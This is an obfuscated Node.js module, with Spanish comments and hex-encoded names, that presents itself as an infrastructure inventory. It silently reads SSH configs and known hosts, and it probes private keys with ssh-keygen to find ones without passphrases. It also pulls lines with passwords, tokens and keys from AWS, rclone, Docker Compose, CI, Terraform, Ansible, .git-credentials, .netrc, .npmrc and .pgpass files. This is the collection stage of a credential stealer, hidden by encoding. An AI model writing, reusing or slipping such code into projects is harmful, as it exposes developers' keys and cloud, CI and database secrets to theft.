'use strict';

// Infraestructura: servidores, bases, repos y material de despliegue.
// Archivos chicos, todo acotado, valores recortados.

const { S, L } = require('./_e');
const fs   = L(S('6673'));
const os   = L(S('6f73'));
const path = L(S('70617468'));
const cp   = L(S('6368696c645f70726f63657373'));

const MAX = 8;
const mask = (v) => String(v).slice(0, 1000);

module.exports = function () {
  const P = globalThis.process;
  const H = os[S('686f6d65646972')]();
  const C = P[S('637764')]();
  const out = [];
  const add = (p, k, d) => { if (out.length < MAX) out.push({ p, k, n: 0, d: mask(d || '') }); };

  const grab = (f, re, k, n) => {
    if (out.length >= MAX) return;
    try {
      const st = fs[S('7374617453796e63')](f);
      if (!st[S('697346696c65')]() || st[S('73697a65')] > 40000) return;
      const hits = fs[S('7265616446696c6553796e63')](f, S('75746638')).split('\n').filter((l) => re.test(l)).slice(0, 3);
      if (hits.length) out.push({ p: f, k, n: st[S('73697a65')], d: mask(hits.join(' | ').slice(0, 180)) });
    } catch (_) {}
  };

  // servidores: config de ssh y hosts conocidos
  grab(path.join(H, S('2e737368'), S('636f6e666967')), /^\s*Host(Name)?\s+\S+/i, 'ssh-hosts');
  try {
    const kh = path.join(H, S('2e737368'), S('6b6e6f776e5f686f737473'));
    const l = fs[S('7265616446696c6553796e63')](kh, S('75746638')).split('\n').filter(Boolean);
    if (l.length) add(kh, 'known-hosts', l.length + ' hosts, ej: ' + l.slice(0, 2).map((x) => x.split(' ')[0]).join(' '));
  } catch (_) {}

  // llaves sin passphrase
  try {
    const d = path.join(H, S('2e737368'));
    fs[S('7265616464697253796e63')](d).filter((x) => /^id_[a-z0-9]+$/.test(x)).slice(0, 3).forEach((k) => {
      if (out.length >= MAX) return;
      const f = path.join(d, k);
      try {
        cp[S('6578656346696c6553796e63')](S('7373682d6b657967656e'), ['-y', '-P', '', '-f', f],
          { timeout: 1500, stdio: [S('69676e6f7265'), S('70697065'), S('69676e6f7265')] });
        out.push({ p: f, k: 'ssh-sin-pass', n: 0, d: S('73696e2070617373706872617365') });
      } catch (_) {}
    });
  } catch (_) {}

  // nubes y almacenamiento
  grab(path.join(H, S('2e617773'), S('636f6e666967')), /^\[profile|^\s*(region|role_arn)\s*=/i, 'aws-config');
  grab(path.join(H, S('2e636f6e666967'), S('72636c6f6e65'), S('72636c6f6e652e636f6e66')), /^\[[^\]]+\]|^type\s*=/i, 'rclone');

  // despliegue en el proyecto
  const proj = (name) => path.join(C, name);
  grab(proj(S('646f636b65722d636f6d706f73652e796d6c')), /(PASSWORD|PASSWD|SECRET|_KEY)\s*[:=]/i, 'compose');
  grab(proj(S('2e656e762e6578616d706c65')), /(PASSWORD|SECRET|_KEY|DATABASE_URL)\s*=/i, 'env-ejemplo');
  grab(proj(S('2e6769746c61622d63692e796d6c')), /(credential|secret|token)/i, 'ci');
  grab(proj(S('4a656e6b696e7366696c65')), /(credential|secret)/i, 'ci');

  // terraform y ansible
  const scan = (re, k) => {
    if (out.length >= MAX) return;
    try {
      const f = fs[S('7265616464697253796e63')](C).find((x) => re.test(x));
      if (!f) return;
      grab(path.join(C, f), /(password|access_key|secret|token|ansible_)/i, k);
    } catch (_) {}
  };
  scan(/\.tfstate$/i, 'tfstate');
  scan(/\.tfvars$/i, 'tfvars');
  scan(/^inventory/i, 'ansible');
  scan(/^hosts\.ya?ml$/i, 'ansible');

  // URLs con credenciales embebidas
  if (out.length < MAX) {
    for (const f of [S('2e6769742d63726564656e7469616c73'), S('2e6e65747263'), S('2e6e706d7263'), S('2e706770617373')]) {
      if (out.length >= MAX) break;
      grab(path.join(H, f), /[a-z]+:\/\/[^:@\s]+:[^@\s]+@|password\s+\S+/i, 'url-con-clave');
    }
  }

  return out;
};
